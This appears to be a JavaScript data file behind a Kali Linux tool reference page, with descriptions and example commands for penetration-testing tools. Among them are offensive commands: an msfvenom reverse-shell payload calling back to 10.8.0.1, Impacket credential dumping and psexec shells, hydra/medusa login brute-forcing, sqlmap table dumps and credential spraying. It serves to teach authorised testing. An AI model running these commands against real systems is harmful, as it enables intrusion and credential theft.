/* Kali Toolkit data. Commands are standard, documented usage examples.
   Use only on systems you own or are explicitly authorised to test. */
window.KALI = [
{
  id:"recon", name:"Information Gathering", emoji:"🛰️",
  desc:"Map a target's footprint before anything else: hosts, open ports, DNS, subdomains and public data. Passive recon reads only public sources; active recon touches the target, so needs authorisation.",
  tools:[
    { name:"nmap", role:"Port / service scanner", tags:["network","scanning","the classic"],
      desc:"The standard network mapper. Finds live hosts, open ports, the services and versions behind them, and the OS, and runs scripted checks (NSE).",
      ex:[
        {c:"nmap -sV -sC -oN scan.txt 192.168.56.0/24", n:"Version detection (-sV) + default safe scripts (-sC) across a subnet, saved to a file."},
        {c:"nmap -p- -T4 10.10.10.5", n:"Scan all 65,535 TCP ports at a faster timing template."},
        {c:"sudo nmap -sU --top-ports 50 10.10.10.5", n:"UDP scan of the 50 most common UDP ports (needs root)."},
        {c:"nmap -sn 192.168.56.0/24", n:"Ping sweep: just discover which hosts are up, no port scan."}
      ],
      learn:"man nmap · https://nmap.org/book/" },
    { name:"masscan", role:"Mass port scanner", tags:["network","fast"],
      desc:"Scans very large address ranges extremely fast by sending packets asynchronously. Use it to find open ports widely, then hand the results to nmap for detail.",
      ex:[
        {c:"sudo masscan 10.0.0.0/8 -p80,443 --rate 10000", n:"Find web ports across a /8 at 10k packets/sec. Keep the rate sane on networks you share."}
      ],
      learn:"man masscan" },
    { name:"dnsenum / dnsrecon", role:"DNS enumeration", tags:["dns","osint"],
      desc:"Pull a domain's DNS records, attempt zone transfers, and brute-force subdomains from a wordlist.",
      ex:[
        {c:"dnsenum example.com", n:"Records, nameservers, MX, zone-transfer attempt and subdomain guesses."},
        {c:"dnsrecon -d example.com -t std", n:"Standard record enumeration with dnsrecon."}
      ],
      learn:"man dnsenum" },
    { name:"theHarvester", role:"OSINT e-mail/host gatherer", tags:["osint","passive"],
      desc:"Collects e-mails, subdomains, hosts and names for a domain from public search engines and data sources — passive, so no packets to the target.",
      ex:[
        {c:"theHarvester -d example.com -b bing,crtsh,duckduckgo", n:"Gather public data about a domain from several sources."}
      ],
      learn:"theHarvester -h" },
    { name:"amass", role:"Attack-surface mapping", tags:["subdomains","osint"],
      desc:"OWASP's in-depth subdomain and external-asset discovery, combining many passive sources with optional active resolution.",
      ex:[
        {c:"amass enum -passive -d example.com", n:"Passive subdomain enumeration (no direct traffic to the target's hosts)."}
      ],
      learn:"amass help" },
    { name:"recon-ng", role:"Recon framework", tags:["osint","framework"],
      desc:"A Metasploit-style framework for OSINT. Modular, keeps results in a workspace database, and has modules for domains, contacts, credentials and more.",
      ex:[
        {c:"recon-ng -w example", n:"Open a named workspace, then use 'marketplace search' and 'modules load' inside the console."}
      ],
      learn:"https://github.com/lanmaster53/recon-ng/wiki" },
    { name:"whatweb", role:"Web fingerprinting", tags:["web","recon"],
      desc:"Identifies the technology behind a website — CMS, server, frameworks, analytics, JS libraries — from one request.",
      ex:[
        {c:"whatweb -a 3 https://example.com", n:"Aggressive (level 3) fingerprint of the site's stack."}
      ],
      learn:"man whatweb" }
  ]
},
{
  id:"vuln", name:"Vulnerability Analysis", emoji:"🩺",
  desc:"Once you know what's running, check it for known weaknesses and misconfigurations.",
  tools:[
    { name:"nmap NSE (vuln)", role:"Scripted vuln checks", tags:["network","scripts"],
      desc:"Nmap's scripting engine includes a 'vuln' category that tests services for well-known issues.",
      ex:[
        {c:"nmap -sV --script vuln 10.10.10.5", n:"Run the vulnerability-detection script category against detected services."}
      ],
      learn:"https://nmap.org/nsedoc/categories/vuln.html" },
    { name:"nikto", role:"Web server scanner", tags:["web","scanning"],
      desc:"Scans a web server for thousands of known dangerous files, outdated versions and common misconfigurations. Noisy — great for labs, obvious in logs.",
      ex:[
        {c:"nikto -h https://example.com", n:"Baseline scan of a single web host."}
      ],
      learn:"man nikto" },
    { name:"OpenVAS / Greenbone", role:"Vuln management", tags:["scanner","enterprise"],
      desc:"A full vulnerability scanner and manager (the Greenbone Community Edition). Authenticated and unauthenticated scans with detailed, scored reports.",
      ex:[
        {c:"sudo gvm-setup && sudo gvm-start", n:"Set up and start the service, then use the web UI at https://127.0.0.1:9392."}
      ],
      learn:"https://greenbone.github.io/docs/" },
    { name:"lynis", role:"System hardening audit", tags:["audit","defensive"],
      desc:"Audits a Linux/Unix host you run it on and scores its hardening — a defender's tool for finding what to fix.",
      ex:[
        {c:"sudo lynis audit system", n:"Audit the local machine and print hardening suggestions."}
      ],
      learn:"man lynis" }
  ]
},
{
  id:"web", name:"Web Application Analysis", emoji:"🕸️",
  desc:"Test web apps for injection, broken access control, hidden content and logic flaws. The biggest attack surface on most engagements.",
  tools:[
    { name:"Burp Suite", role:"Web proxy / testing suite", tags:["proxy","web","essential"],
      desc:"The industry-standard intercepting proxy. Sits between your browser and the app so you can read, edit and replay every request; includes a repeater, intruder (fuzzer), decoder and scanner.",
      ex:[
        {c:"burpsuite &", n:"Launch, set your browser proxy to 127.0.0.1:8080, install Burp's CA cert, then browse the target to build the sitemap."}
      ],
      learn:"https://portswigger.net/burp/documentation" },
    { name:"OWASP ZAP", role:"Web proxy / scanner", tags:["proxy","web","free"],
      desc:"A free, open-source alternative to Burp from OWASP. Intercepting proxy plus an automated active scanner and spider.",
      ex:[
        {c:"zaproxy &", n:"GUI proxy + scanner."},
        {c:"zap-cli quick-scan -s all https://example.com", n:"Headless quick scan from the command line."}
      ],
      learn:"https://www.zaproxy.org/docs/" },
    { name:"sqlmap", role:"SQL injection", tags:["web","database","automation"],
      desc:"Automates finding and exploiting SQL injection. Detects the injection, fingerprints the DB, and can dump tables — on apps you're authorised to test.",
      ex:[
        {c:"sqlmap -u 'https://example.com/item?id=1' --batch --dbs", n:"Test the id parameter and, if injectable, list databases. --batch takes default answers."},
        {c:"sqlmap -r request.txt --level 3 --risk 2", n:"Replay a saved Burp request and test harder."}
      ],
      learn:"man sqlmap · https://github.com/sqlmapproject/sqlmap/wiki" },
    { name:"gobuster / ffuf", role:"Content & path fuzzing", tags:["web","brute","discovery"],
      desc:"Discover hidden directories, files, virtual hosts and parameters by trying a wordlist against the server. ffuf is fast and flexible; gobuster is simple and solid.",
      ex:[
        {c:"gobuster dir -u https://example.com -w /usr/share/wordlists/dirb/common.txt", n:"Brute-force directories and files."},
        {c:"ffuf -u https://example.com/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt", n:"Same idea with ffuf; FUZZ marks where each word goes."},
        {c:"ffuf -u https://example.com -H 'Host: FUZZ.example.com' -w subs.txt", n:"Virtual-host discovery by fuzzing the Host header."}
      ],
      learn:"gobuster --help · ffuf -h" },
    { name:"wpscan", role:"WordPress scanner", tags:["web","cms"],
      desc:"Enumerates WordPress version, plugins, themes and users, and checks them against a vulnerability database.",
      ex:[
        {c:"wpscan --url https://example.com --enumerate vp,u", n:"List vulnerable plugins and users. Add --api-token for the vuln feed."}
      ],
      learn:"man wpscan" },
    { name:"wfuzz", role:"Web fuzzer", tags:["web","fuzzing"],
      desc:"A flexible fuzzer for any part of an HTTP request — useful for parameter discovery and testing input handling.",
      ex:[
        {c:"wfuzz -c -z file,wordlist.txt --hc 404 https://example.com/FUZZ", n:"Fuzz the path, hide 404 responses (--hc)."}
      ],
      learn:"man wfuzz" }
  ]
},
{
  id:"db", name:"Database Assessment", emoji:"🗄️",
  desc:"Connect to, enumerate and test database servers.",
  tools:[
    { name:"sqlmap", role:"SQLi & DB takeover", tags:["database","web"],
      desc:"Beyond web injection, sqlmap can connect through an injection point to enumerate and (where authorised) read a database directly.",
      ex:[
        {c:"sqlmap -u '...' -D shopdb -T users --dump", n:"Dump a specific table once an injection is confirmed."}
      ],
      learn:"https://github.com/sqlmapproject/sqlmap/wiki" },
    { name:"mdb-tools / mssql / mysql clients", role:"DB clients", tags:["database","clients"],
      desc:"Native clients ship so you can connect to found databases with discovered credentials.",
      ex:[
        {c:"mysql -h 10.10.10.5 -u root -p", n:"Connect to a MySQL/MariaDB server."},
        {c:"impacket-mssqlclient user@10.10.10.5 -windows-auth", n:"Connect to MS SQL Server (via Impacket)."}
      ],
      learn:"man mysql" }
  ]
},
{
  id:"passwords", name:"Password Attacks", emoji:"🔑",
  desc:"Test credential strength: crack captured hashes offline, or try logins against a service (online). Only against your own accounts/hashes or an authorised engagement.",
  tools:[
    { name:"hashcat", role:"GPU hash cracking", tags:["cracking","offline","gpu"],
      desc:"The fastest password-hash cracker, using your GPU. Works on a huge range of hash types with dictionary, rule, mask and hybrid attacks.",
      ex:[
        {c:"hashcat -m 0 -a 0 hashes.txt rockyou.txt", n:"-m 0 = MD5, -a 0 = dictionary attack with the rockyou wordlist."},
        {c:"hashcat -m 1000 hashes.txt rockyou.txt -r rules/best64.rule", n:"NTLM hashes with a mutation rule set."},
        {c:"hashcat -m 22000 handshake.hc22000 -a 3 '?d?d?d?d?d?d?d?d'", n:"WPA2 with a mask attack (eight digits)."}
      ],
      learn:"https://hashcat.net/wiki/" },
    { name:"John the Ripper", role:"Hash cracking", tags:["cracking","offline"],
      desc:"The versatile CPU cracker. 'Jumbo' build auto-detects many formats and includes helpers that turn files (zip, pdf, ssh keys) into crackable hashes.",
      ex:[
        {c:"john --wordlist=rockyou.txt hashes.txt", n:"Dictionary attack; John auto-detects the format."},
        {c:"zip2john secret.zip > zip.hash && john zip.hash", n:"Crack a password-protected zip you own."}
      ],
      learn:"man john" },
    { name:"hydra", role:"Online login brute-forcer", tags:["online","brute","network"],
      desc:"Tries username/password combinations against live network services (SSH, FTP, HTTP forms, RDP and many more). Online attacks are noisy and can lock accounts — get authorisation and go gently.",
      ex:[
        {c:"hydra -l admin -P rockyou.txt ssh://10.10.10.5", n:"Try a wordlist of passwords for user 'admin' over SSH."},
        {c:"hydra -L users.txt -P pass.txt 10.10.10.5 http-post-form '/login:user=^USER^&pass=^PASS^:Invalid'", n:"Brute-force a web login form; the last field is the failure string."}
      ],
      learn:"man hydra" },
    { name:"medusa / ncrack", role:"Login brute-forcers", tags:["online","brute"],
      desc:"Alternatives to hydra. Medusa is modular and parallel; ncrack is from the nmap project and tuned for network auth.",
      ex:[
        {c:"medusa -h 10.10.10.5 -u admin -P rockyou.txt -M ssh", n:"Medusa against SSH."}
      ],
      learn:"man medusa" },
    { name:"hashid / name-that-hash", role:"Identify hashes", tags:["utility"],
      desc:"Tells you what kind of hash you have, so you pick the right -m/format for hashcat or John.",
      ex:[
        {c:"hashid '$1$abc...'", n:"Identify a hash string's likely type(s)."}
      ],
      learn:"hashid -h" },
    { name:"crunch / cewl", role:"Wordlist generation", tags:["wordlists"],
      desc:"crunch builds wordlists from character sets and patterns; cewl scrapes a website to build a custom wordlist from its own text.",
      ex:[
        {c:"crunch 8 8 -t Pass@%%% > list.txt", n:"Generate 8-char candidates matching a pattern."},
        {c:"cewl https://example.com -w words.txt", n:"Build a wordlist from the target site's language."}
      ],
      learn:"man crunch" }
  ]
},
{
  id:"wireless", name:"Wireless Attacks", emoji:"📶",
  desc:"Audit Wi-Fi security. Capturing frames puts your adapter in monitor mode; only test networks you own or are hired to assess.",
  tools:[
    { name:"aircrack-ng suite", role:"Wi-Fi auditing", tags:["wifi","wpa","capture"],
      desc:"The core Wi-Fi toolkit: airmon-ng (monitor mode), airodump-ng (capture), aireplay-ng (inject), aircrack-ng (crack the captured handshake).",
      ex:[
        {c:"sudo airmon-ng start wlan0", n:"Put the adapter into monitor mode."},
        {c:"sudo airodump-ng wlan0mon", n:"List nearby networks and clients; note the BSSID and channel."},
        {c:"sudo aircrack-ng -w rockyou.txt capture.cap", n:"Crack a captured WPA2 handshake against a wordlist (your own network)."}
      ],
      learn:"https://www.aircrack-ng.org/doku.php" },
    { name:"wifite", role:"Automated Wi-Fi audit", tags:["wifi","automation"],
      desc:"Wraps the aircrack suite (and others) to automate auditing nearby networks with sensible defaults.",
      ex:[
        {c:"sudo wifite", n:"Interactive: pick targets and it handles capture and cracking."}
      ],
      learn:"wifite -h" },
    { name:"kismet", role:"Wireless detector/sniffer", tags:["wifi","monitoring"],
      desc:"Passively detects and logs wireless networks and devices (Wi-Fi, Bluetooth and more) — great for surveys and spotting rogue APs.",
      ex:[
        {c:"sudo kismet -c wlan0", n:"Start capturing on an interface; browse the web UI at http://localhost:2501."}
      ],
      learn:"https://www.kismetwireless.net/docs/" },
    { name:"hcxdumptool / hcxtools", role:"Capture for hashcat", tags:["wifi","wpa"],
      desc:"Capture WPA material and convert it to the hc22000 format hashcat cracks.",
      ex:[
        {c:"hcxpcapngtool -o hash.hc22000 capture.pcapng", n:"Convert a capture for hashcat mode 22000."}
      ],
      learn:"man hcxpcapngtool" }
  ]
},
{
  id:"exploit", name:"Exploitation", emoji:"💥",
  desc:"Frameworks to develop, test and run exploits against vulnerabilities you've confirmed in an authorised scope.",
  tools:[
    { name:"Metasploit Framework", role:"Exploitation framework", tags:["framework","essential"],
      desc:"The best-known exploitation framework: a huge library of exploit and auxiliary modules, payloads, and the Meterpreter post-exploitation agent. Learn its workflow (search → use → set options → run) and it covers most of an engagement.",
      ex:[
        {c:"msfconsole", n:"Start the console. Then: search <term>, use <module>, show options, set RHOSTS ..., run."},
        {c:"db_nmap -sV 10.10.10.5", n:"Run nmap from inside msfconsole so results land in the workspace database."},
        {c:"use auxiliary/scanner/smb/smb_version", n:"Example of a safe auxiliary (information) module."}
      ],
      learn:"https://docs.metasploit.com/" },
    { name:"msfvenom", role:"Payload generator", tags:["payloads"],
      desc:"Generates and encodes standalone payloads (reverse shells, meterpreter) in many formats for use in authorised tests.",
      ex:[
        {c:"msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.8.0.1 LPORT=4444 -f elf -o shell.elf", n:"A reverse-shell ELF that calls back to your listener (which you set up with a Metasploit handler)."}
      ],
      learn:"msfvenom -h" },
    { name:"searchsploit (Exploit-DB)", role:"Exploit search", tags:["exploits","offline"],
      desc:"Searches a local copy of Exploit-DB so you can find public proof-of-concept exploits for a product and version, offline.",
      ex:[
        {c:"searchsploit apache 2.4.49", n:"Find known exploits for a specific version."},
        {c:"searchsploit -m 50383", n:"Copy (mirror) an exploit's source into the current folder to review before use."}
      ],
      learn:"man searchsploit" },
    { name:"Impacket", role:"Windows/AD protocol toolkit", tags:["windows","ad","network"],
      desc:"A collection of Python scripts for Windows network protocols — essential for Active Directory testing (SMB, Kerberos, remote execution, secrets).",
      ex:[
        {c:"impacket-secretsdump domain/user:pass@10.10.10.5", n:"Dump secrets with valid credentials on an authorised AD target."},
        {c:"impacket-psexec domain/user:pass@10.10.10.5", n:"Get a shell via the psexec technique."}
      ],
      learn:"https://github.com/fortra/impacket" }
  ]
},
{
  id:"sniff", name:"Sniffing & Spoofing", emoji:"👂",
  desc:"Capture and analyse network traffic, and test how a network handles spoofed packets. Capturing others' traffic without consent is unlawful — stay in scope.",
  tools:[
    { name:"Wireshark", role:"Packet analyser", tags:["capture","analysis","essential"],
      desc:"The gold-standard graphical packet analyser. Capture live or open a pcap, then filter and dissect protocols down to the byte. Indispensable for understanding what's on the wire and for debugging.",
      ex:[
        {c:"wireshark &", n:"GUI. Use display filters like  http  or  ip.addr == 10.10.10.5 && tcp.port == 80."}
      ],
      learn:"https://www.wireshark.org/docs/" },
    { name:"tcpdump", role:"CLI packet capture", tags:["capture","cli"],
      desc:"The command-line sniffer. Perfect on remote/headless boxes to capture to a file you later open in Wireshark.",
      ex:[
        {c:"sudo tcpdump -i eth0 -w cap.pcap port 80", n:"Capture HTTP traffic on eth0 to a file."},
        {c:"sudo tcpdump -i eth0 -nn host 10.10.10.5", n:"Live view of packets to/from one host, no name resolution."}
      ],
      learn:"man tcpdump" },
    { name:"Ettercap / Bettercap", role:"MITM framework", tags:["mitm","network"],
      desc:"Frameworks for man-in-the-middle testing on a LAN (ARP spoofing, traffic capture, module-based attacks). Bettercap is the modern, scriptable one.",
      ex:[
        {c:"sudo bettercap -iface eth0", n:"Interactive session; e.g. net.probe on, then arp.spoof on — only on a lab network you control."}
      ],
      learn:"https://www.bettercap.org/" },
    { name:"responder", role:"LLMNR/NBT-NS poisoner", tags:["windows","capture"],
      desc:"Answers Windows name-resolution broadcasts to capture authentication hashes on an authorised internal test. A staple of AD assessments.",
      ex:[
        {c:"sudo responder -I eth0", n:"Listen on an interface and record captured hashes for offline cracking."}
      ],
      learn:"man responder" }
  ]
},
{
  id:"post", name:"Post-Exploitation & AD", emoji:"🧭",
  desc:"After access is gained in scope: enumerate, escalate privileges, and map Active Directory.",
  tools:[
    { name:"BloodHound", role:"AD attack-path mapping", tags:["ad","graph"],
      desc:"Collects Active Directory relationships and draws them as a graph, revealing paths from a low-privilege user to Domain Admin. A collector (SharpHound) gathers the data; BloodHound visualises it.",
      ex:[
        {c:"bloodhound-python -d corp.local -u user -p pass -c all -ns 10.10.10.5", n:"Python collector; import the JSON into the BloodHound GUI."}
      ],
      learn:"https://bloodhound.readthedocs.io/" },
    { name:"CrackMapExec / NetExec", role:"AD swiss-army knife", tags:["ad","smb","automation"],
      desc:"Sweeps a network with credentials to check access, enumerate shares/users and run commands at scale across Windows hosts. NetExec (nxc) is the maintained fork.",
      ex:[
        {c:"nxc smb 10.10.10.0/24 -u user -p pass", n:"Spray a credential across a subnet and see where it works."}
      ],
      learn:"https://www.netexec.wiki/" },
    { name:"linPEAS / winPEAS", role:"Privilege-escalation scout", tags:["privesc","enumeration"],
      desc:"Scripts that run on a compromised host to highlight privilege-escalation opportunities (writable files, SUID binaries, stored creds, misconfigs).",
      ex:[
        {c:"./linpeas.sh | tee peas.txt", n:"Enumerate a Linux host and save the colour-coded findings."}
      ],
      learn:"https://github.com/peass-ng/PEASS-ng" }
  ]
},
{
  id:"re", name:"Reverse Engineering", emoji:"🔬",
  desc:"Pull apart binaries and malware to understand what they do.",
  tools:[
    { name:"Ghidra", role:"Decompiler / disassembler", tags:["re","free","nsa"],
      desc:"A powerful free reverse-engineering suite (from the NSA) with an excellent decompiler that turns machine code back into readable C-like pseudocode.",
      ex:[
        {c:"ghidra &", n:"Create a project, import a binary, let auto-analysis run, then read the Decompiler window."}
      ],
      learn:"https://ghidra-sre.org/" },
    { name:"radare2 / Cutter", role:"RE framework", tags:["re","cli","gui"],
      desc:"radare2 is a scriptable command-line RE framework; Cutter is its graphical front-end (with its own decompiler).",
      ex:[
        {c:"r2 -A ./binary", n:"Open with analysis; then 'afl' lists functions, 'pdf @ main' disassembles main."}
      ],
      learn:"https://book.rada.re/" },
    { name:"gdb (+ pwndbg/GEF)", role:"Debugger", tags:["debug","exploit-dev"],
      desc:"The GNU debugger, supercharged by plugins like pwndbg or GEF for exploit development — inspect memory, registers and crashes.",
      ex:[
        {c:"gdb ./binary", n:"Then: break main, run, info registers, x/20x $rsp."}
      ],
      learn:"man gdb" },
    { name:"binwalk", role:"Firmware analysis", tags:["firmware","forensics"],
      desc:"Scans binary/firmware images for embedded files and filesystems, and can extract them.",
      ex:[
        {c:"binwalk -e firmware.bin", n:"Find and extract embedded content from a firmware image."}
      ],
      learn:"man binwalk" }
  ]
},
{
  id:"forensics", name:"Forensics", emoji:"🧪",
  desc:"Recover and examine data from disks, memory and files — incident response and analysis.",
  tools:[
    { name:"Autopsy / Sleuth Kit", role:"Disk forensics", tags:["disk","investigation"],
      desc:"The Sleuth Kit is a set of CLI disk-forensics tools; Autopsy is the graphical case-management front-end for timelines, deleted files and keyword search.",
      ex:[
        {c:"autopsy &", n:"GUI case tool; add a disk image as a data source."},
        {c:"fls -r -m / disk.img", n:"List files (including deleted) for a timeline, with Sleuth Kit."}
      ],
      learn:"https://www.sleuthkit.org/" },
    { name:"Volatility 3", role:"Memory forensics", tags:["memory","ir"],
      desc:"Analyses RAM captures to find running processes, network connections, injected code and more — central to incident response.",
      ex:[
        {c:"vol -f mem.raw windows.pslist", n:"List processes that were running in a Windows memory image."}
      ],
      learn:"https://volatility3.readthedocs.io/" },
    { name:"foremost / scalpel", role:"File carving", tags:["recovery"],
      desc:"Recover files from a disk image or raw data by their signatures, even without a filesystem.",
      ex:[
        {c:"foremost -i disk.img -o recovered/", n:"Carve recoverable files into an output folder."}
      ],
      learn:"man foremost" },
    { name:"exiftool", role:"Metadata reader", tags:["metadata","osint"],
      desc:"Reads (and writes) metadata in images, documents and media — GPS, camera, author, timestamps. Useful in both forensics and OSINT.",
      ex:[
        {c:"exiftool photo.jpg", n:"Show all embedded metadata, including any GPS coordinates."}
      ],
      learn:"man exiftool" }
  ]
},
{
  id:"report", name:"Reporting & Workflow", emoji:"📝",
  desc:"The deliverable is the report. These help you stay organised and write it up.",
  tools:[
    { name:"Faraday / Dradis", role:"Collaboration & reporting", tags:["reporting","team"],
      desc:"Platforms to centralise findings from many tools, let a team collaborate, and generate client-ready reports.",
      ex:[
        {c:"faraday-server", n:"Start the server, then import tool output and manage findings in the web UI."}
      ],
      learn:"https://docs.faradaysec.com/" },
    { name:"CherryTree", role:"Hierarchical notes", tags:["notes"],
      desc:"A note-taking app with a tree structure and code blocks — a favourite for keeping engagement notes, commands and screenshots together.",
      ex:[
        {c:"cherrytree &", n:"One node per host/finding; paste commands and output as you go."}
      ],
      learn:"https://www.giuspen.net/cherrytree/" },
    { name:"flameshot / scrot", role:"Screenshots", tags:["evidence"],
      desc:"Capture annotated screenshots for evidence in the report.",
      ex:[
        {c:"flameshot gui", n:"Select a region and annotate it before saving."}
      ],
      learn:"man flameshot" }
  ]
}
];

/* A short, sensible starting workflow shown at the top of 'All'. */
window.KALI_WORKFLOW = [
  "Get written authorisation and a defined scope first.",
  "Recon: map hosts and services (nmap), plus passive OSINT (theHarvester, amass).",
  "Enumerate each service in depth (whatweb, gobuster, enum scripts).",
  "Analyse for known vulns (nmap --script vuln, nikto, OpenVAS).",
  "Exploit only what's in scope (Metasploit, verified public exploits).",
  "Post-exploit: enumerate and escalate (linPEAS, BloodHound) — carefully.",
  "Document everything as you go and write the report (CherryTree, Faraday)."
];
